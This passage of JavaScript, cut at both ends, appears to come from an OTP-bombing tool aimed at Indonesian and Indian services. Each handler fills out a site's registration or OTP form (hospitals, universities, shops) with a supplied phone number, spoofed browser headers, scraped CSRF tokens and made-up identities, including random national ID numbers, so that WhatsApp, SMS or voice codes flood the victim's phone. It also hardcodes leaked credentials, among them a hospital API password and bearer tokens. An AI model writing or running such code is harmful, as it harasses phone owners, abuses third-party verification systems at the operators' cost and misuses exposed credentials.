                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;

                    const randomName = Array.from({length: Math.floor(Math.random() * 6) + 5}, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');
                    const randomEmail = `${Array.from({length: 10}, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('')}@gmail.com`;
                    const birthYear = new Date().getFullYear() - Math.floor(Math.random() * 21 + 20);
                    const birthMonth = String(Math.floor(Math.random() * 12) + 1).padStart(2, '0');
                    const birthDay = String(Math.floor(Math.random() * 28) + 1).padStart(2, '0');
                    const birthdate = `${birthYear}-${birthMonth}-${birthDay}`;
                    const password = 'Xvision666@';

                    const headers = {
                        'Accept': 'application/json, text/plain, */*',
                        'Accept-Language': getRandomAcceptLanguage(),
                        'Authorization': 'Bearer null',
                        'Connection': 'keep-alive',
                        'Content-Type': 'application/json',
                        'Origin': 'https://tabungansenyum.merries.co.id',
                        'Referer': 'https://tabungansenyum.merries.co.id/',
                        'Sec-Fetch-Dest': 'empty',
                        'Sec-Fetch-Mode': 'cors',
                        'Sec-Fetch-Site': 'same-site',
                        'User-Agent': profile.userAgent,
                        'sec-ch-ua': profile.secChUa,
                        'sec-ch-ua-mobile': profile.secChUaMobile,
                        'sec-ch-ua-platform': profile.secChUaPlatform
                    };

                    let token = null;

                    try {
                        const regResp = await fetchApi('https://api.tabungansenyum.merries.co.id/api/register', {
                            method: 'POST',
                            headers,
                            body: JSON.stringify({
                                name: randomName,
                                email: randomEmail,
                                whatsapp: raw,
                                birthdate: birthdate,
                                password: password,
                                password_confirmation: password,
                                referral_code: '',
                                type: 'default',
                                children: [{ name: 'haha', gender: 'male', birthdate: '2025-08-06' }],
                                city: 1105
                            })
                        });

                        const regData = await regResp.json();
                        if (regData?.status === 'success') {
                            token = regData?.data?.token || null;
                        } else {
                            token = regData?.data?.token || null;
                        }
                    } catch (e) {
                    }

                    const otpHeaders = { ...headers, 'Authorization': token ? `Bearer ${token}` : 'Bearer null' };

                    return fetchApi('https://api.tabungansenyum.merries.co.id/api/send-otp', {
                        method: 'POST',
                        headers: otpHeaders,
                        body: JSON.stringify({
                            whatsapp: raw
                        })
                    });
                }, (data) => data?.status === 'success')
            },

            // UKU
            {
                name: 'UKU',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;

                    const imei = Array.from({length: 32}, () => '0123456789abcdef'[Math.floor(Math.random() * 16)]).join('');

                    return fetchApi('https://gateway.ukuindo.com/entrance/v3/getcode', {
                        method: 'POST',
                        headers: {
                            'Host': 'gateway.ukuindo.com',
                            'Accept': 'application/json',
                            'Appsflyerid': '1739206918799-3547019681597550358',
                            'Device': 'ANDROID',
                            'Distinctid': 'undefined',
                            'Imei': imei,
                            'Version': '6092201',
                            'Versioncode': '6.9.22',
                            'Accept-Language': 'id_ID',
                            'Adid': '',
                            'Channel': 'GooglePlay',
                            'Product': 'uku',
                            'Content-Type': 'application/json',
                            'User-Agent': 'okhttp/4.9.2'
                        },
                        body: JSON.stringify({
                            phone: raw,
                            smsType: 'VOICE_SMS',
                            channel: 'GooglePlay',
                            appInstanceId: ''
                        })
                    });
                }, (data, response) => {
                    if (data?.code === 0 || data?.success) return true;
                    if (response?.status === 200) return true;
                    return false;
                })
            },

            // SPP
            {
                name: 'SPP',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw.substring(1);

                    const nama = Array.from({length: Math.floor(Math.random() * 6) + 5}, () => 'ABCDEFGHIJKLMNOPQRSTUVWXYZ'[Math.floor(Math.random() * 26)]).join('');
                    const emailPrefix = Array.from({length: 12}, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('');
                    const email = `${emailPrefix}@gmail.com`;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://pmb.spp.ac.id/registrasi', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://pmb.spp.ac.id/',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    return fetchApi('https://pmb.spp.ac.id/registrasi/ajaxRegistrasi', {
                        method: 'POST',
                        headers: {
                            'Accept': 'application/json, text/javascript, */*; q=0.01',
                            'Accept-Language': getRandomAcceptLanguage(),
                            'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'Origin': 'https://pmb.spp.ac.id',
                            'Referer': 'https://pmb.spp.ac.id/registrasi',
                            'Sec-Fetch-Dest': 'empty',
                            'Sec-Fetch-Mode': 'cors',
                            'Sec-Fetch-Site': 'same-origin',
                            'User-Agent': profile.userAgent,
                            'X-Requested-With': 'XMLHttpRequest',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            nama: nama,
                            email: email,
                            phone_country_id: '100',
                            no_hp: raw,
                            id_jalur_masuk: '',
                            id_timeline: 'ffa2eb2b-d7d7-4a65-9ec0-224253b1a68b',
                            pilihan1: '71cabe65-f6f0-48f5-9e42-17406d1f4a0d',
                            entry_information: '9'
                        }).toString()
                    });
                }, (data) => data?.message?.title === 'Sukses')
            },

            // OPTIKMELAWAI
            {
                name: 'OPTIKMELAWAI',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else if (!raw.startsWith('62')) raw = '62' + raw;

                    const name = Array.from({length: 10}, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');
                    const password = 'Xvision' + Math.floor(Math.random() * 900 + 100) + '@';
                    const birthDate = `${Math.floor(Math.random() * 26) + 1980}-${String(Math.floor(Math.random() * 12) + 1).padStart(2, '0')}-${String(Math.floor(Math.random() * 28) + 1).padStart(2, '0')}`;
                    const sex = String(Math.floor(Math.random() * 2) + 1);
                    const authToken = 'a6a84b1f1e604d683fbef2295c2262373eba254197a1e14ab3a1e95a4394e4debf13560e5dbd66ab1e628aa3e73d3667d11f083077e562169b78d2ef2f3d285542a22f5ae174badd1313593deb5ec4389c75de38055b4964969a8323f031d47a6b35b3af4a096a08d6dddc2bf616c36bbeea1602b5b8a041650909107c207ed9';


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://optikmelawai.com/', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const boundary = '----WebKitFormBoundary' + Array.from({length: 16}, () => '0123456789abcdef'[Math.floor(Math.random() * 16)]).join('');
                    const parts = [];
                    const addField = (fieldName, value) => {
                        parts.push(`--${boundary}`);
                        parts.push(`Content-Disposition: form-data; name="${fieldName}"`);
                        parts.push('');
                        parts.push(value);
                    };
                    addField('name', name);
                    addField('sex', sex);
                    addField('birth_date', birthDate);
                    addField('mobile_number', raw);
                    addField('password', password);
                    addField('repassword', password);
                    parts.push(`--${boundary}--`);
                    const body = parts.join('\r\n') + '\r\n';

                    return fetchApi('https://api.optikmelawai.com/api/v3/auth/register/1', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'authorization': `Bearer ${authToken}`,
                            'content-type': `multipart/form-data; boundary=${boundary}`,
                            'language': 'id',
                            'origin': 'https://optikmelawai.com',
                            'referer': 'https://optikmelawai.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-site',
                            'user-agent': profile.userAgent,
                            'x-unique-user': `GA1.1.${Math.floor(Math.random() * 9000 + 1000)}.${Math.floor(Math.random() * 9000000000 + 1000000000)}`,
                            'cookie': cookieJar
                        },
                        body
                    });
                }, (data) => data?.status === true)
            },

            // SAVEETHA
            {
                name: 'SAVEETHA',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else if (!raw.startsWith('62')) raw = '62' + raw;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://360.saveetha.com/onboarding/', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://360.saveetha.com/',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    return fetchApi('https://360.saveetha.com/onboarding/api/send_otp.php', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded',
                            'origin': 'https://360.saveetha.com',
                            'referer': 'https://360.saveetha.com/onboarding/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            phone: raw,
                            channel: 'whatsapp',
                            is_nri: '1'
                        }).toString()
                    });
                }, (data) => data?.success === true)
            },

            // PROFALCONS
            {
                name: 'PROFALCONS',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw.substring(1);

                    const boundary = '----WebKitFormBoundary' + Array.from({length: 16}, () => '0123456789abcdef'[Math.floor(Math.random() * 16)]).join('');

                    const parts = [];
                    parts.push(`--${boundary}`);
                    parts.push('Content-Disposition: form-data; name="action"');
                    parts.push('');
                    parts.push('send_otp');
                    parts.push(`--${boundary}`);
                    parts.push('Content-Disposition: form-data; name="phoneNo"');
                    parts.push('');
                    parts.push(raw);
                    parts.push(`--${boundary}`);
                    parts.push('Content-Disposition: form-data; name="countryCode"');
                    parts.push('');
                    parts.push('+62');
                    parts.push(`--${boundary}--`);
                    const body = parts.join('\r\n') + '\r\n';

                    return fetchApi('https://pro-falcons.com/otpHandler.php', {
                        method: 'POST',
                        headers: {
                            'Accept': '*/*',
                            'Accept-Language': getRandomAcceptLanguage(),
                            'Connection': 'keep-alive',
                            'Content-Type': `multipart/form-data; boundary=${boundary}`,
                            'Origin': 'https://pro-falcons.com',
                            'Referer': 'https://pro-falcons.com/contactus.php?product_id=MzI4ODkw&product_name=Six%20Clamp%20Perfect%20Binding%20Machine%3A%20Falcon-HEXA&com_id=MjA4NzEz',
                            'Sec-Fetch-Dest': 'empty',
                            'Sec-Fetch-Mode': 'cors',
                            'Sec-Fetch-Site': 'same-origin',
                            'User-Agent': profile.userAgent,
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform
                        },
                        body
                    });
                }, (data) => data?.statusCode === 201)
            },

            // ALLEPPEY
            {
                name: 'ALLEPPEY',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '+' + raw;
                    else if (raw.startsWith('0')) raw = '+62' + raw.substring(1);
                    else raw = '+62' + raw;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://alleppeyhouseboatclub.com/houseboat/5-bedroom-luxury-houseboat-with-upper-deck-in-alleppey/', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://alleppeyhouseboatclub.com/',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    let nonce = null;

                    const scriptMatches = html.match(/var\s+nq_auth_obj\s*=\s*(\{[\s\S]*?\});/);
                    if (scriptMatches) {
                        try {
                            const obj = JSON.parse(scriptMatches[1]);
                            nonce = obj?.nq_auth_otp_send_nonce;
                        } catch (e) {
                        }
                    }

                    if (!nonce) return getResp;

                    return fetchApi('https://alleppeyhouseboatclub.com/wp-admin/admin-ajax.php', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'https://alleppeyhouseboatclub.com',
                            'referer': 'https://alleppeyhouseboatclub.com/houseboat/5-bedroom-luxury-houseboat-with-upper-deck-in-alleppey/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            nq_whatsapp_number: raw,
                            section: 'otp',
                            action: 'nq_send_auth_otp',
                            nq_auth_nonce: nonce,
                            nq_auth_type: 'validate'
                        }).toString()
                    });
                }, (data) => data?.success === true && data?.data?.success === true)
            },

            // PLANETGADGET
            {
                name: 'PLANETGADGET',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;

                    const randomName = Array.from({length: 8}, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');
                    const randomEmail = `user${Math.floor(Math.random() * 90000000 + 10000000)}@gmail.com`;
                    const randomBirth = `200${Math.floor(Math.random() * 10)}-${String(Math.floor(Math.random() * 12) + 1).padStart(2, '0')}-${String(Math.floor(Math.random() * 28) + 1).padStart(2, '0')}`;


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const baseUrl = 'http://member.planetgadget.store/QR.aspx';
                    const params = 'r=EB11EF3E78E89B23D0E22A418DFDB091&l=1';

                    const getResp = await fetchApi(`${baseUrl}?${params}`, {
                        headers: {
                            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'Accept-Language': getRandomAcceptLanguage(),
                            'Cache-Control': 'max-age=0',
                            'Connection': 'keep-alive',
                            'Upgrade-Insecure-Requests': '1',
                            'User-Agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    const viewstate = html.match(/<input[^>]*name="__VIEWSTATE"[^>]*value="([^"]*)"/)?.[1] || '';
                    const viewstateGen = html.match(/<input[^>]*name="__VIEWSTATEGENERATOR"[^>]*value="([^"]*)"/)?.[1] || '';
                    const eventValidation = html.match(/<input[^>]*name="__EVENTVALIDATION"[^>]*value="([^"]*)"/)?.[1] || '';

                    return fetchApi(`${baseUrl}?${params}`, {
                        method: 'POST',
                        headers: {
                            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'Accept-Language': getRandomAcceptLanguage(),
                            'Cache-Control': 'max-age=0',
                            'Connection': 'keep-alive',
                            'Content-Type': 'application/x-www-form-urlencoded',
                            'Origin': 'http://member.planetgadget.store',
                            'Referer': `${baseUrl}?${params}`,
                            'Upgrade-Insecure-Requests': '1',
                            'User-Agent': profile.userAgent,
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            __EVENTTARGET: '',
                            __EVENTARGUMENT: '',
                            __VIEWSTATE: viewstate,
                            __VIEWSTATEGENERATOR: viewstateGen,
                            __EVENTVALIDATION: eventValidation,
                            txtStoreName: 'PlanetGadget Denpasar 1',
                            txtPhoneNo: raw,
                            txtFullName: randomName,
                            txtEmail: randomEmail,
                            txtBirthDay: randomBirth,
                            ctrlCity: 'Jakarta Selatan',
                            ctrlHobby: 'Culinary',
                            ctrlOccupation: 'Others',
                            BtnSubmit: 'DAFTAR',
                            txtOtp1: '',
                            txtOtp2: '',
                            txtOtp3: '',
                            txtOtp4: '',
                            txtOtp5: '',
                            txtStoreID: 'PG-5',
                            txtClubCode: '',
                            txtSchemeCode: '',
                            txtCityHidden: 'Jakarta Selatan'
                        }).toString()
                    });
                }, (data, response) => response?.status === 200)
            },

            // KLIKQRIS
            {
                name: 'KLIKQRIS',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = '0' + raw.substring(2);
                    else if (!raw.startsWith('0')) raw = '0' + raw;

                    const randomName = Array.from({length: 8}, () => 'abcdefghijklmnopqrstuvwxyz'[Math.floor(Math.random() * 26)]).join('');
                    const randomEmail = `user${Math.floor(Math.random() * 90000000 + 10000000)}@gmail.com`;
                    const randomPassword = 'Xvision666@';


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://klikqris.com/daftar', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'none',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    let csrfToken = null;
                    const inputMatch = html.match(/<input[^>]*name="_token"[^>]*value="([^"]+)"/);
                    if (inputMatch) csrfToken = inputMatch[1];
                    if (!csrfToken) {
                        const metaMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                        if (metaMatch) csrfToken = metaMatch[1];
                    }
                    if (!csrfToken) return getResp;

                    return fetchApi('https://klikqris.com/register/process', {
                        method: 'POST',
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'cache-control': 'max-age=0',
                            'content-type': 'application/x-www-form-urlencoded',
                            'origin': 'https://klikqris.com',
                            'referer': 'https://klikqris.com/daftar',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'same-origin',
                            'sec-fetch-user': '?1',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent,
                            'cookie': cookieJar
                        },
                        body: new URLSearchParams({
                            _token: csrfToken,
                            name: randomName,
                            email: randomEmail,
                            phone: raw,
                            password: randomPassword,
                            password_confirmation: randomPassword,
                            otp_method: 'whatsapp'
                        }).toString()
                    });
                }, (data, response) => {
                    if (response?.url && (response.url.includes('/otp') || response.url.includes('/verify') || response.url.includes('/verifikasi'))) return true;
                    if (response?.status === 200) return true;
                    return false;
                })
            },

            // RSH
            {
                name: 'RSH',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw.substring(1);


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
                            if (name && value !== undefined) cookieJar += (cookieJar ? '; ' : '') + name + '=' + value;
                        });
                    };

                    const getResp = await fetchApi('https://registration.rsh.co.id/input-no-handphone', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'none',
                            'upgrade-insecure-requests': '1',
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const postResp = await fetchApi('https://registration.rsh.co.id/do/input-no-hp', {
                        method: 'POST',
                        headers: {
                            'Accept': 'application/json, text/plain, */*',
                            'Accept-Language': getRandomAcceptLanguage(),
                            'Content-Type': 'application/json;charset=UTF-8',
                            'Origin': 'https://registration.rsh.co.id',
                            'Referer': 'https://registration.rsh.co.id/input-no-handphone',
                            'Sec-Fetch-Dest': 'empty',
                            'Sec-Fetch-Mode': 'cors',
                            'Sec-Fetch-Site': 'same-origin',
                            'User-Agent': profile.userAgent,
                            'X-API-KEY': 'Basic IAX98QfdGEvYrLS12gQsQ49asY12lO1fPc1oumMM2jLBOgoJAjkAdcadj021',
                            'X-CSRF-TOKEN': 'undefined',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'cookie': cookieJar
                        },
                        body: JSON.stringify({
                            no_hp: raw,
                            type: 'add'
                        })
                    });
                    updateCookies(postResp);

                    if (postResp.status === 200) {
                        const text = await postResp.clone().text();
                        if (!text || text.trim() === '') return postResp;
                        try {
                            const data = JSON.parse(text);
                            if (data?.status === 'success' || data?.success === true) return postResp;
                        } catch (e) {
                        }
                    }

                    return fetchApi('https://registration.rsh.co.id/verifikasi-otp', {
                        headers: {
                            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'Accept-Language': getRandomAcceptLanguage(),
                            'Connection': 'keep-alive',
                            'Referer': 'https://registration.rsh.co.id/input-no-handphone',
                            'Sec-Fetch-Dest': 'document',
                            'Sec-Fetch-Mode': 'navigate',
                            'Sec-Fetch-Site': 'same-origin',
                            'Sec-Fetch-User': '?1',
                            'Upgrade-Insecure-Requests': '1',
                            'User-Agent': profile.userAgent,
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'cookie': cookieJar
                        }
                    });
                }, (data, response) => response?.status === 200)
            },

            // RS AZRA
            {
                name: 'RS AZRA',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw;
                    else if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else raw = '62' + raw;

                    const loginResp = await fetchApi('https://jonggrang.rsazra.co.id/auth/v1/login', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://rsazra.co.id',
                            'referer': 'https://rsazra.co.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-site',
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify({
                            username: 'rsazra',
                            password: '44Ri3SRs4zR@!2024'
                        })
                    });

                    const loginData = await loginResp.json();
                    if (!loginData?.status) return loginResp;

                    const accessToken = loginData?.data?.access_token;
                    if (!accessToken) return loginResp;

                    return fetchApi('https://jonggrang.rsazra.co.id/api/tera/otp_code', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'authorization': `Bearer ${accessToken}`,
                            'content-type': 'application/json',
                            'origin': 'https://rsazra.co.id',
                            'referer': 'https://rsazra.co.id/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-site',
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify({
                            phone: raw
                        })
                    });
                }, (data) => data?.status === true && data?.code === 200)
            },

            // UNPATTI
            {
                name: 'UNPATTI',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw;
                    else if (raw.startsWith('0')) raw = '62' + raw.substring(1);
                    else raw = '62' + raw;

                    const randomName = ['Budi', 'Siti', 'Agus', 'Dewi', 'Rudi', 'Ani', 'Joko', 'Rina', 'Andi', 'Maya'][Math.floor(Math.random() * 10)] + Math.floor(Math.random() * 900 + 100);
                    const randomStr = Array.from({length: 10}, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('');
                    const randomEmail = `user${randomStr}@gmail.com`;
                    const randomNik = Array.from({length: 16}, () => '0123456789'[Math.floor(Math.random() * 10)]).join('');
                    const year = Math.floor(Math.random() * 9) + 2000;
                    const month = String(Math.floor(Math.random() * 12) + 1).padStart(2, '0');
                    const day = String(Math.floor(Math.random() * 28) + 1).padStart(2, '0');
                    const tanggalLahir = `${year}-${month}-${day}`;
                    const randomPass = Array.from({length: 6}, () => 'abcdefghijklmnopqrstuvwxyz0123456789'[Math.floor(Math.random() * 36)]).join('');
                    const password = `Xvision${randomPass}`;

                    return fetchApi('https://mandiri.pmb.unpatti.ac.id/api/v1/register/request-otp', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'connection': 'keep-alive',
                            'content-type': 'application/json',
                            'origin': 'https://mandiri.pmb.unpatti.ac.id',
                            'referer': 'https://mandiri.pmb.unpatti.ac.id/register',
                            'sec-fetch-dest': 'empty',
                            'sec-fetch-mode': 'cors',
                            'sec-fetch-site': 'same-origin',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify({
                            nama: randomName,
                            email: randomEmail,
                            no_telp: raw,
                            nik: randomNik,
                            tanggal_lahir: tanggalLahir,
                            password: password,
                            password_confirmation: password
                        })
                    });
                }, (data) => {
                    const msg = data?.message || '';
                    if (msg.includes('Kode verifikasi telah dikirim') || msg.includes('WhatsApp')) return true;
                    return false;
                })
            },

            // TIPTOP
            {
                name: 'TIPTOP',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('62')) raw = raw.substring(2);
                    else if (raw.startsWith('0')) raw = raw.substring(1);


                    let cookieJar = '';
                    const updateCookies = (resp) => {
                        const setCookie = resp.headers.get('set-cookie');
                        if (!setCookie) return;
                        setCookie.split(',').forEach(c => {
                            const parts = c.trim().split(';');
                            const [name, value] = parts[0].split('=');
